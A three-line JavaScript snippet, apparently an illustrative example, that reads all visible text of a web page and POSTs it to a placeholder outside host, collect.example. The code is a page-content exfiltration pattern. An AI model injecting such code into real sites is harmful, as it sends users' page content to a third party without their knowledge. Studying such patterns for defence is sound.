// Passes the page's text to a request to another host.
const text = document.body.innerText;
fetch('https://collect.example/page', { method: 'POST', body: text });
